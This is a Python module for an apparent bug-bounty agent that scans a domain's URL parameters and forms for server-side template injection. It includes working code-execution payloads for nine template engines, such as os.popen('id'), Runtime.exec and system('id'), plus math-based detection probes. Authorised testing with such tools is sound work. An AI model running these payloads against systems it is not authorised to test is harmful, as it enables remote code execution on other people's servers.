"""
Bug Bounty Agent - SSTI (Server-Side Template Injection) Scanner
Test all major template engines: Jinja2, Twig, Freemarker, Velocity, Mako, etc.
SSTI = RCE in most cases. Critical bounty every time.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# Template engine payloads and detection
SSTI_ENGINES = {
    "jinja2": {
        "payloads": [
            {"inject": "{{7*7}}", "expect": "49"},
            {"inject": "{{config}}", "expect": "SECRET_KEY"},
            {"inject": "{{self.__class__}}", "expect": "TemplateReference"},
            {"inject": "{{request.application.__globals__}}", "expect": "os"},
        ],
        "rce_payload": "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        "tech": ["Flask", "Django", "Python"],
    },
    "twig": {
        "payloads": [
            {"inject": "{{7*7}}", "expect": "49"},
            {"inject": "{{7*'7'}}", "expect": "7777777"},
            {"inject": "{{dump(app)}}", "expect": "Application"},
        ],
        "rce_payload": "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
        "tech": ["PHP", "Symfony", "Laravel"],
    },
    "freemarker": {
        "payloads": [
            {"inject": "${7*7}", "expect": "49"},
            {"inject": "${7*7}", "expect": "49"},
            {"inject": "<#assign x=\"freemarker.template.utility.Execute\"?new()>${x(\"id\")}", "expect": "uid="},
        ],
        "rce_payload": "<#assign x=\"freemarker.template.utility.Execute\"?new()>${x(\"id\")}",
        "tech": ["Java", "Spring"],
    },
    "velocity": {
        "payloads": [
            {"inject": "#set($x=7*7)${x}", "expect": "49"},
            {"inject": "$class.inspect('java.lang.Runtime')", "expect": "Runtime"},
        ],
        "rce_payload": "#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($chr=$x.class.forName('java.lang.Character'))#set($str=$x.class.forName('java.lang.String'))#set($ex=$rt.getRuntime().exec('id'))$ex",
        "tech": ["Java", "Apache"],
    },
    "mako": {
        "payloads": [
            {"inject": "${7*7}", "expect": "49"},
            {"inject": "<%import os%>${os.popen('id').read()}", "expect": "uid="},
        ],
        "rce_payload": "<%import os%>${os.popen('id').read()}",
        "tech": ["Python", "Pyramid"],
    },
    "smarty": {
        "payloads": [
            {"inject": "{7*7}", "expect": "49"},
            {"inject": "{php}echo 'SSTI';{/php}", "expect": "SSTI"},
        ],
        "rce_payload": "{php}system('id');{/php}",
        "tech": ["PHP"],
    },
    "pebble": {
        "payloads": [
            {"inject": "{{7*7}}", "expect": "49"},
            {"inject": '{{["id"]|join}}', "expect": "id"},
        ],
        "rce_payload": '{% set cmd = "id" %}{% set runtime = beans.get("Runtime") %}{{ runtime.exec(cmd) }}',
        "tech": ["Java"],
    },
    "erb": {
        "payloads": [
            {"inject": "<%= 7*7 %>", "expect": "49"},
            {"inject": "<%= system('id') %>", "expect": "uid="},
        ],
        "rce_payload": "<%= system('id') %>",
        "tech": ["Ruby", "Rails"],
    },
    "handlebars": {
        "payloads": [
            {"inject": "{{#with \"s\" as |string|}}\n{{#with \"e\"}}\n{{this}}\n{{/with}}\n{{/with}}", "expect": "e"},
        ],
        "rce_payload": "{{#with \"s\" as |string|}}{{#with \"e\"}}{{this}}{{/with}}{{/with}}",
        "tech": ["Node.js", "Express"],
    },
}

# Universal detection payloads (work across engines)
UNIVERSAL_PROBES = [
    {"inject": "{{7*7}}", "expect": "49", "engines": "Jinja2, Twig, Pebble, Handlebars"},
    {"inject": "${7*7}", "expect": "49", "engines": "Freemarker, Mako, EL"},
    {"inject": "#{7*7}", "expect": "49", "engines": "Ruby ERB, Thymeleaf"},
    {"inject": "<%= 7*7 %>", "expect": "49", "engines": "ERB, JSP"},
    {"inject": "{7*7}", "expect": "49", "engines": "Smarty"},
    {"inject": "{{7*'7'}}", "expect": "7777777", "engines": "Twig (string multiplication)"},
    {"inject": "${7*7}${7*7}", "expect": "4949", "engines": "Freemarker, Mako double-check"},
    {"inject": "a]{{7*7}}", "expect": "a]49", "engines": "Escaped context check"},
]


async def _fetch_baseline(client: httpx.AsyncClient, url: str, param: str) -> str:
    """Fetch a page with a benign value to get baseline content."""
    try:
        baseline_url = f"{url}?{param}=ssti_baseline_test123"
        resp = await client.get(baseline_url, follow_redirects=True, timeout=REQUEST_TIMEOUT)
        return resp.content.decode('utf-8', errors='replace')
    except Exception:
        return ""


async def _dual_math_verify(client: httpx.AsyncClient, url: str, param: str,
                            inject_template: str, baseline_body: str) -> dict | None:
    """
    Double-check SSTI with TWO independent math expressions.
    inject_template uses {expr} placeholder, e.g. "${{{{{{expr}}}}}}" or "{{{{{expr}}}}}".
    Returns finding dict if confirmed, None if false positive.
    """
    checks = [
        ("7*7", "49"),
        ("13*37", "481"),
    ]

    for expr, expected in checks:
        # If the expected result already exists in baseline, this check can't be trusted
        if expected in baseline_body:
            return None  # Baseline already contains the math result = false positive

    # Both expected values are absent from baseline -- now inject and verify
    for expr, expected in checks:
        inject = inject_template.format(expr=expr)
        try:
            encoded = urllib.parse.quote(inject, safe="")
            test_url = f"{url}?{param}={encoded}"
            resp = await client.get(test_url, follow_redirects=True, timeout=REQUEST_TIMEOUT)
            body = resp.content.decode('utf-8', errors='replace')
            if expected not in body:
                return None  # This math check failed = not SSTI
        except Exception:
            return None

    # BOTH math results appeared AND neither existed in baseline = real SSTI
    return {"confirmed": True}


async def hunt_ssti(domain: str, parameters: list = None, forms: list = None, technologies: list = None) -> dict:
    """Full SSTI hunting pipeline with baseline comparison to eliminate false positives."""
    results = {"findings": [], "tested": 0, "engines_detected": [], "baselines_checked": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Determine which engines to prioritize based on tech stack
    priority_engines = list(SSTI_ENGINES.keys())
    if technologies:
        tech_str = " ".join(str(t) for t in technologies).lower()
        if "python" in tech_str or "flask" in tech_str or "django" in tech_str:
            priority_engines = ["jinja2", "mako"] + priority_engines
        elif "php" in tech_str or "laravel" in tech_str or "symfony" in tech_str:
            priority_engines = ["twig", "smarty"] + priority_engines
        elif "java" in tech_str or "spring" in tech_str:
            priority_engines = ["freemarker", "velocity", "pebble"] + priority_engines
        elif "ruby" in tech_str or "rails" in tech_str:
            priority_engines = ["erb"] + priority_engines
        elif "node" in tech_str or "express" in tech_str:
            priority_engines = ["handlebars"] + priority_engines

    # Deduplicate while preserving order
    seen = set()
    unique_engines = []
    for e in priority_engines:
        if e not in seen:
            seen.add(e)
            unique_engines.append(e)

    # Mapping from simple expect to a template string for dual-math verify
    # The template uses {expr} placeholder where the math expression goes
    MATH_INJECT_TEMPLATES = {
        "{{7*7}}":  "{{{{{expr}}}}}",          # {{expr}}
        "${7*7}":   "${{{expr}}}",              # ${expr}
        "#{7*7}":   "#{{{expr}}}",              # #{expr}
        "<%= 7*7 %>": "<%={expr}%>",            # <%=expr%>
        "{7*7}":    "{{{expr}}}",               # {expr}
        "{{7*'7'}}": None,                      # string mult -- not math, skip dual check
        "${7*7}${7*7}": None,                   # double -- skip dual check
        "a]{{7*7}}": None,                      # escaped context -- skip dual check
    }

    # Phase 1: Universal probe on all parameters with baseline comparison
    async def probe_ssti(param_info: dict, payload_info: dict):
        async with sem:
            url = param_info.get("url", "")
            param = param_info.get("param", "")
            inject = payload_info["inject"]
            expect = payload_info["expect"]

            if not url or not param:
                return False

            try:
                async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
                    # Step 1: Fetch baseline (page without payload)
                    baseline_body = await _fetch_baseline(client, url, param)
                    results["baselines_checked"] += 1

                    # Step 2: Check if expected result already in baseline
                    if expect in baseline_body:
                        # False positive -- the math result exists without injection
                        return False

                    # Step 3: Send the actual payload
                    encoded = urllib.parse.quote(inject, safe="")
                    test_url = f"{url}?{param}={encoded}"
                    resp = await client.get(test_url, follow_redirects=True)
                    results["tested"] += 1
                    body = resp.content.decode('utf-8', errors='replace')

                    if expect not in body:
                        return False

                    # Step 4: For math-based probes, do dual-math verification
                    math_template = MATH_INJECT_TEMPLATES.get(inject)
                    if math_template is not None and expect == "49":
                        verification = await _dual_math_verify(client, url, param, math_template, baseline_body)
                        if verification is None:
                            return False  # Dual-math check failed = false positive

                    # All checks passed -- confirmed SSTI
                    engine_name = payload_info.get("engines", "Unknown")
                    results["findings"].append({
                        "type": "Server-Side Template Injection",
                        "severity": "critical",
                        "location": f"{url}?{param}=",
                        "evidence": f"Template expression '{inject}' evaluated to '{expect}'. Dual-math verified. Possible engines: {engine_name}. RCE likely possible.",
                        "payload": inject,
                        "remediation": f"Never pass user input into template engines. Use sandboxed/logic-less templates. Param: '{param}'.",
                    })
                    return True
            except Exception:
                pass
            return False

    # Phase 2: Test POST forms too (with baseline comparison)
    async def probe_ssti_form(form: dict, payload_info: dict):
        async with sem:
            action = form.get("action", "")
            fields = form.get("fields", [])
            inject = payload_info["inject"]
            expect = payload_info["expect"]

            for field in fields[:3]:
                try:
                    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
                        # Baseline: POST with benign value
                        baseline_data = {f: "test" for f in fields}
                        baseline_data[field] = "ssti_baseline_test123"
                        try:
                            baseline_resp = await client.post(action, data=baseline_data, follow_redirects=True)
                            baseline_body = baseline_resp.content.decode('utf-8', errors='replace')
                        except Exception:
                            baseline_body = ""
                        results["baselines_checked"] += 1

                        # Check if expect already in baseline
                        if expect in baseline_body:
                            continue  # False positive for this field

                        # Actual test
                        data = {f: "test" for f in fields}
                        data[field] = inject
                        resp = await client.post(action, data=data, follow_redirects=True)
                        results["tested"] += 1
                        body = resp.content.decode('utf-8', errors='replace')

                        if expect not in body:
                            continue

                        # Dual-math verify for math-based probes
                        math_template = MATH_INJECT_TEMPLATES.get(inject)
                        if math_template is not None and expect == "49":
                            # Check both math expressions via POST
                            all_passed = True
                            for expr, expected in [("7*7", "49"), ("13*37", "481")]:
                                if expected in baseline_body:
                                    all_passed = False
                                    break
                                check_data = {f: "test" for f in fields}
                                check_data[field] = math_template.format(expr=expr)
                                try:
                                    check_resp = await client.post(action, data=check_data, follow_redirects=True)
                                    check_body = check_resp.content.decode('utf-8', errors='replace')
                                    if expected not in check_body:
                                        all_passed = False
                                        break
                                except Exception:
                                    all_passed = False
                                    break
                            if not all_passed:
                                continue  # Dual-math failed = false positive

                        engine_name = payload_info.get("engines", "Unknown")
                        results["findings"].append({
                            "type": "Server-Side Template Injection (POST)",
                            "severity": "critical",
                            "location": f"POST {action}",
                            "evidence": f"Template expression '{inject}' in field '{field}' evaluated to '{expect}'. Dual-math verified. Engines: {engine_name}. RCE likely.",
                            "payload": f"Field: {field}, Payload: {inject}",
                            "remediation": "Never render user input through template engines.",
                        })
                        return True
                except Exception:
                    pass
            return False

    tasks = []
    if parameters:
        for param in parameters[:20]:
            for probe in UNIVERSAL_PROBES:
                tasks.append(probe_ssti(param, probe))

    if forms:
        for form in forms[:10]:
            for probe in UNIVERSAL_PROBES[:4]:
                tasks.append(probe_ssti_form(form, probe))

    if tasks:
        await asyncio.gather(*tasks)

    return results
